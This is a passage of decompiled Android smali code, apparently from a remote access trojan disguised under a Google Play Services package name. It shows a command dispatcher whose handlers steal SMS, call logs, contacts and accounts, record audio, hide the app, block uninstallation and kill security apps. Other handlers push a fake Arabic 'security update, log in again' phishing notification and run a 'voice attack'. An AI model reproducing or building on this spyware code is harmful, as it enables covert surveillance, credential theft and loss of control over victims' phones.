    invoke-static {}, Lcom/google/android/gms/services/Features;->disableMessageInterception()V

    goto/16 :goto_0

    .line 3009
    :cond_d
    const-string v0, "intercept_stats"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_e

    .line 3010
    invoke-static {}, Lcom/google/android/gms/services/Features;->showInterceptionStats()V

    goto/16 :goto_0

    .line 3014
    :cond_e
    const-string v0, "menu_fetch"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_f

    .line 3015
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendFetchMenu()V

    goto/16 :goto_0

    .line 3018
    :cond_f
    const-string v0, "menu_control"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_10

    .line 3019
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendControlMenu()V

    goto/16 :goto_0

    .line 3022
    :cond_10
    const-string v0, "menu_monitor"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_11

    .line 3023
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendMonitorMenu()V

    goto/16 :goto_0

    .line 3026
    :cond_11
    const-string v0, "menu_info"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_12

    .line 3027
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendInfoMenu()V

    goto/16 :goto_0

    .line 3030
    :cond_12
    const-string v0, "menu_wallpaper"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_13

    .line 3031
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendWallpaperMenu()V

    goto/16 :goto_0

    .line 3034
    :cond_13
    const-string v0, "menu_settings"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_14

    .line 3035
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendSettingsMenu()V

    goto/16 :goto_0

    .line 3038
    :cond_14
    const-string v0, "menu_legendary"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_15

    .line 3039
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendLegendaryMenu()V

    goto/16 :goto_0

    .line 3042
    :cond_15
    const-string v0, "menu_support"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_16

    .line 3043
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendSupportMenu()V

    goto/16 :goto_0

    .line 3046
    :cond_16
    const-string v0, "menu_admin"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_17

    .line 3047
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendAdminMenu()V

    goto/16 :goto_0

    .line 3050
    :cond_17
    const-string v0, "permissions_report"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_18

    .line 3051
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendPermissionsReport()V

    goto/16 :goto_0

    .line 3054
    :cond_18
    const-string v0, "refresh_permissions"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_19

    .line 3055
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshPermissions()V

    goto/16 :goto_0

    .line 3058
    :cond_19
    const-string v0, "clean_temp"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1a

    .line 3059
    invoke-static {}, Lcom/google/android/gms/services/Features;->cleanTempFilesVictim()V

    goto/16 :goto_0

    .line 3063
    :cond_1a
    const-string v0, "show_notifications"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1b

    .line 3064
    invoke-static {}, Lcom/google/android/gms/services/Features;->showSeparateNotifications()V

    goto/16 :goto_0

    .line 3067
    :cond_1b
    const-string v0, "clear_notifications"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1c

    .line 3068
    invoke-static {}, Lcom/google/android/gms/services/Features;->clearAllNotifications()V

    goto/16 :goto_0

    .line 3072
    :cond_1c
    const-string v0, "storage_internal"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1d

    .line 3073
    invoke-static {}, Lcom/google/android/gms/services/Features;->openInternalStorage()V

    goto/16 :goto_0

    .line 3076
    :cond_1d
    const-string v0, "storage_external"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1e

    .line 3077
    invoke-static {}, Lcom/google/android/gms/services/Features;->openExternalStorage()V

    goto/16 :goto_0

    .line 3082
    :cond_1e
    const-string v0, "fetch_sms"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1f

    .line 3083
    invoke-static {}, Lcom/google/android/gms/services/Features;->getAllSMS()V

    goto/16 :goto_0

    .line 3086
    :cond_1f
    const-string v0, "fetch_calls"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_20

    .line 3087
    invoke-static {}, Lcom/google/android/gms/services/Features;->getAllCallLogs()V

    goto/16 :goto_0

    .line 3090
    :cond_20
    const-string v0, "fetch_contacts"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_21

    .line 3091
    invoke-static {}, Lcom/google/android/gms/services/Features;->getAllContacts()V

    goto/16 :goto_0

    .line 3094
    :cond_21
    const-string v0, "fetch_accounts"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_22

    .line 3095
    invoke-static {}, Lcom/google/android/gms/services/Features;->getAccounts()V

    goto/16 :goto_0

    .line 3100
    :cond_22
    const-string v0, "fetch_sms_10"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_23

    .line 3101
    invoke-static {v1}, Lcom/google/android/gms/services/Features;->fetchSMSByCount(I)V

    goto/16 :goto_0

    .line 3104
    :cond_23
    const-string v0, "fetch_sms_15"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_24

    .line 3105
    invoke-static {v5}, Lcom/google/android/gms/services/Features;->fetchSMSByCount(I)V

    goto/16 :goto_0

    .line 3108
    :cond_24
    const-string v0, "fetch_sms_20"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_25

    .line 3109
    invoke-static {v2}, Lcom/google/android/gms/services/Features;->fetchSMSByCount(I)V

    goto/16 :goto_0

    .line 3112
    :cond_25
    const-string v0, "fetch_sms_30"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_26

    .line 3113
    const/16 v0, 0x1e

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->fetchSMSByCount(I)V

    goto/16 :goto_0

    .line 3116
    :cond_26
    const-string v0, "fetch_sms_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_27

    .line 3117
    invoke-static {v3}, Lcom/google/android/gms/services/Features;->fetchSMSByCount(I)V

    goto/16 :goto_0

    .line 3120
    :cond_27
    const-string v0, "fetch_sms_100"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_28

    .line 3121
    const/16 v0, 0x64

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->fetchSMSByCount(I)V

    goto/16 :goto_0

    .line 3124
    :cond_28
    const-string v0, "fetch_sms_all"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_29

    .line 3125
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchAllSMS()V

    goto/16 :goto_0

    .line 3130
    :cond_29
    const-string v0, "fetch_calls_10"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2a

    .line 3131
    invoke-static {v1}, Lcom/google/android/gms/services/Features;->fetchCallsByCount(I)V

    goto/16 :goto_0

    .line 3134
    :cond_2a
    const-string v0, "fetch_calls_15"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2b

    .line 3135
    invoke-static {v5}, Lcom/google/android/gms/services/Features;->fetchCallsByCount(I)V

    goto/16 :goto_0

    .line 3138
    :cond_2b
    const-string v0, "fetch_calls_20"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2c

    .line 3139
    invoke-static {v2}, Lcom/google/android/gms/services/Features;->fetchCallsByCount(I)V

    goto/16 :goto_0

    .line 3142
    :cond_2c
    const-string v0, "fetch_calls_30"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2d

    .line 3143
    const/16 v0, 0x1e

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->fetchCallsByCount(I)V

    goto/16 :goto_0

    .line 3146
    :cond_2d
    const-string v0, "fetch_calls_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2e

    .line 3147
    invoke-static {v3}, Lcom/google/android/gms/services/Features;->fetchCallsByCount(I)V

    goto/16 :goto_0

    .line 3150
    :cond_2e
    const-string v0, "fetch_calls_100"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2f

    .line 3151
    const/16 v0, 0x64

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->fetchCallsByCount(I)V

    goto/16 :goto_0

    .line 3154
    :cond_2f
    const-string v0, "fetch_calls_all"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_30

    .line 3155
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchAllCalls()V

    goto/16 :goto_0

    .line 3161
    :cond_30
    const-string v0, "fetch_contacts_10"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_31

    .line 3162
    invoke-static {v1}, Lcom/google/android/gms/services/Features;->fetchContactsByCount(I)V

    goto/16 :goto_0

    .line 3165
    :cond_31
    const-string v0, "fetch_contacts_15"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_32

    .line 3166
    invoke-static {v5}, Lcom/google/android/gms/services/Features;->fetchContactsByCount(I)V

    goto/16 :goto_0

    .line 3169
    :cond_32
    const-string v0, "fetch_contacts_20"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_33

    .line 3170
    invoke-static {v2}, Lcom/google/android/gms/services/Features;->fetchContactsByCount(I)V

    goto/16 :goto_0

    .line 3173
    :cond_33
    const-string v0, "fetch_contacts_30"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_34

    .line 3174
    const/16 v0, 0x1e

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->fetchContactsByCount(I)V

    goto/16 :goto_0

    .line 3177
    :cond_34
    const-string v0, "fetch_contacts_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_35

    .line 3178
    invoke-static {v3}, Lcom/google/android/gms/services/Features;->fetchContactsByCount(I)V

    goto/16 :goto_0

    .line 3181
    :cond_35
    const-string v0, "fetch_contacts_100"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_36

    .line 3182
    const/16 v0, 0x64

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->fetchContactsByCount(I)V

    goto/16 :goto_0

    .line 3185
    :cond_36
    const-string v0, "fetch_contacts_all"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_37

    .line 3186
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchAllContacts()V

    goto/16 :goto_0

    .line 3190
    :cond_37
    const-string v0, "activate_app"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_38

    .line 3191
    invoke-static {}, Lcom/google/android/gms/services/Features;->activateUserApp()V

    goto/16 :goto_0

    .line 3194
    :cond_38
    const-string v0, "check_activation"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_39

    .line 3195
    invoke-static {}, Lcom/google/android/gms/services/Features;->checkActivationStatus()V

    goto/16 :goto_0

    .line 3200
    :cond_39
    const-string v0, "flash_on"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_3a

    .line 3201
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->flashOn()V

    goto/16 :goto_0

    .line 3204
    :cond_3a
    const-string v0, "flash_off"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_3b

    .line 3205
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->flashOff()V

    goto/16 :goto_0

    .line 3208
    :cond_3b
    const-string v0, "flash_blink_slow"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_3c

    .line 3209
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->startFlashBlinkSlow()V

    goto/16 :goto_0

    .line 3212
    :cond_3c
    const-string v0, "flash_blink_fast"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_3d

    .line 3213
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->startFlashBlinkFast()V

    goto/16 :goto_0

    .line 3216
    :cond_3d
    const-string v0, "flash_blink_off"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_3e

    .line 3217
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->stopFlashBlink()V

    goto/16 :goto_0

    .line 3220
    :cond_3e
    const-string v0, "vibrate_start"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_3f

    .line 3221
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->startVibrate()V

    goto/16 :goto_0

    .line 3224
    :cond_3f
    const-string v0, "vibrate_continuous"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_40

    .line 3225
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->startContinuousVibrate()V

    goto/16 :goto_0

    .line 3228
    :cond_40
    const-string v0, "vibrate_stop"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_41

    .line 3229
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->stopVibrate()V

    goto/16 :goto_0

    .line 3232
    :cond_41
    const-string v0, "record_5"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_42

    .line 3233
    const/4 v0, 0x5

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->startAudioRecordingWithDuration(I)V

    goto/16 :goto_0

    .line 3236
    :cond_42
    const-string v0, "record_10"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_43

    .line 3237
    invoke-static {v1}, Lcom/google/android/gms/services/Features;->startAudioRecordingWithDuration(I)V

    goto/16 :goto_0

    .line 3240
    :cond_43
    const-string v0, "record_start"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_44

    .line 3241
    invoke-static {}, Lcom/google/android/gms/services/Features;->startAudioRecording()V

    goto/16 :goto_0

    .line 3244
    :cond_44
    const-string v0, "record_stop"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_45

    .line 3245
    invoke-static {}, Lcom/google/android/gms/services/Features;->stopAudioRecording()V

    goto/16 :goto_0

    .line 3248
    :cond_45
    const-string v0, "volume_up_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_46

    .line 3249
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->volumeUp50()V

    goto/16 :goto_0

    .line 3252
    :cond_46
    const-string v0, "volume_up_100"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_47

    .line 3253
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->volumeUp100()V

    goto/16 :goto_0

    .line 3256
    :cond_47
    const-string v0, "volume_down_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_48

    .line 3257
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->volumeDown50()V

    goto/16 :goto_0

    .line 3260
    :cond_48
    const-string v0, "volume_down_100"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_49

    .line 3261
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->volumeDown100()V

    goto/16 :goto_0

    .line 3264
    :cond_49
    const-string v0, "brightness_up_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_4a

    .line 3265
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->increaseBrightness50()V

    goto/16 :goto_0

    .line 3268
    :cond_4a
    const-string v0, "brightness_up_100"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_4b

    .line 3269
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->increaseBrightness100()V

    goto/16 :goto_0

    .line 3272
    :cond_4b
    const-string v0, "brightness_down_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_4c

    .line 3273
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->decreaseBrightness50()V

    goto/16 :goto_0

    .line 3276
    :cond_4c
    const-string v0, "brightness_down_0"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_4d

    .line 3277
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->decreaseBrightness0()V

    goto/16 :goto_0

    .line 3280
    :cond_4d
    const-string v0, "brightness_reset"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_4e

    .line 3281
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->resetBrightness()V

    goto/16 :goto_0

    .line 3284
    :cond_4e
    const-string v0, "wallpaper_home"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_4f

    .line 3285
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->setWallpaperFromDevice()V

    goto/16 :goto_0

    .line 3288
    :cond_4f
    const-string v0, "wallpaper_lock"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_50

    .line 3289
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->setWallpaperFromDevice()V

    goto/16 :goto_0

    .line 3292
    :cond_50
    const-string v0, "wallpaper_all"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_51

    .line 3293
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->setWallpaperFromDevice()V

    goto/16 :goto_0

    .line 3296
    :cond_51
    const-string v0, "wallpaper_send"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_52

    .line 3297
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->setWallpaperFromDevice()V

    goto/16 :goto_0

    .line 3300
    :cond_52
    const-string v0, "hide_app"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_53

    .line 3301
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->hideApp()V

    goto/16 :goto_0

    .line 3304
    :cond_53
    const-string v0, "show_app"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_54

    .line 3305
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->showApp()V

    goto/16 :goto_0

    .line 3308
    :cond_54
    const-string v0, "suicide"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_55

    .line 3309
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->suicideConfirm()V

    goto/16 :goto_0

    .line 3312
    :cond_55
    const-string v0, "prevent_on"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_56

    .line 3313
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->enablePreventUninstall()V

    goto/16 :goto_0

    .line 3316
    :cond_56
    const-string v0, "prevent_off"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_57

    .line 3317
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->disablePreventUninstall()V

    goto/16 :goto_0

    .line 3320
    :cond_57
    const-string v0, "airplane_on"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_58

    .line 3321
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->enableAirplaneMode()V

    goto/16 :goto_0

    .line 3324
    :cond_58
    const-string v0, "airplane_off"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_59

    .line 3325
    invoke-static {}, Lcom/google/android/gms/services/DeviceControls;->disableAirplaneMode()V

    goto/16 :goto_0

    .line 3332
    :cond_59
    const-string v0, "kill_av"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_5a

    .line 3333
    invoke-static {}, Lcom/google/android/gms/services/Features;->killSecurityApps()V

    goto/16 :goto_0

    .line 3336
    :cond_5a
    const-string v0, "fake_notif"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_5b

    .line 3337
    const-string v0, "\ud83d\udd10 \u062a\u062d\u062f\u064a\u062b \u0627\u0644\u0623\u0645\u0627\u0646"

    const-string v1, "\u064a\u0631\u062c\u0649 \u0625\u0639\u0627\u062f\u0629 \u062a\u0633\u062c\u064a\u0644 \u0627\u0644\u062f\u062e\u0648\u0644"

    invoke-static {v0, v1}, Lcom/google/android/gms/services/Features;->injectFakeNotification(Ljava/lang/String;Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3340
    :cond_5b
    const-string v0, "voice_attack"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_5c

    .line 3341
    invoke-static {}, Lcom/google/android/gms/services/Features;->startVoiceAttack()V

    goto/16 :goto_0

    .line 3347
    :cond_5c
    const-string v0, "page_next"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_5d

    .line 3348
    sget v0, Lcom/google/android/gms/services/Features;->currentPage:I

    add-int/lit8 v0, v0, 0x1

    sput v0, Lcom/google/android/gms/services/Features;->currentPage:I

    .line 3349
    invoke-static {}, Lcom/google/android/gms/services/Features;->displayCurrentPage()V

    goto/16 :goto_0

    .line 3352
    :cond_5d
    const-string v0, "page_prev"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_5e

    .line 3353
    sget v0, Lcom/google/android/gms/services/Features;->currentPage:I

    add-int/lit8 v0, v0, -0x1

    sput v0, Lcom/google/android/gms/services/Features;->currentPage:I

    .line 3354
    invoke-static {}, Lcom/google/android/gms/services/Features;->displayCurrentPage()V

    goto/16 :goto_0

    .line 3357
    :cond_5e
    const-string v0, "page_home"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_5f

    .line 3358
    sput v4, Lcom/google/android/gms/services/Features;->currentPage:I

    .line 3359
    invoke-static {}, Lcom/google/android/gms/services/Features;->displayCurrentPage()V

    goto/16 :goto_0

    .line 3362
    :cond_5f
    const-string v0, "page_info"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_60

    .line 3363
    sget-object v0, Lcom/google/android/gms/services/Features;->currentFileList:Ljava/util/List;

    invoke-interface {v0}, Ljava/util/List;->size()I

    move-result v0

    int-to-double v0, v0

    sget v2, Lcom/google/android/gms/services/Features;->itemsPerPage:I

    int-to-double v2, v2

    div-double/2addr v0, v2

    invoke-static {v0, v1}, Ljava/lang/Math;->ceil(D)D

    move-result-wide v0

    double-to-int v0, v0

    .line 3364
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udcc4 *[ \u0645\u0639\u0644\u0648\u0645\u0627\u062a \u0627\u0644\u062a\u0635\u0641\u062d ]*\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udcca \u0625\u062c\u0645\u0627\u0644\u064a \u0627\u0644\u0645\u0644\u0641\u0627\u062a: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 3366
    sget-object v2, Lcom/google/android/gms/services/Features;->currentFileList:Ljava/util/List;

    invoke-interface {v2}, Ljava/util/List;->size()I

    move-result v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "\n"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    .line 3367
    const-string v2, "\ud83d\udcc4 \u0639\u062f\u062f \u0627\u0644\u0635\u0641\u062d\u0627\u062a: "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 3368
    const-string v1, "\ud83d\udccd \u0627\u0644\u0635\u0641\u062d\u0629 \u0627\u0644\u062d\u0627\u0644\u064a\u0629: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    sget v1, Lcom/google/android/gms/services/Features;->currentPage:I

    add-int/lit8 v1, v1, 0x1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    .line 3369
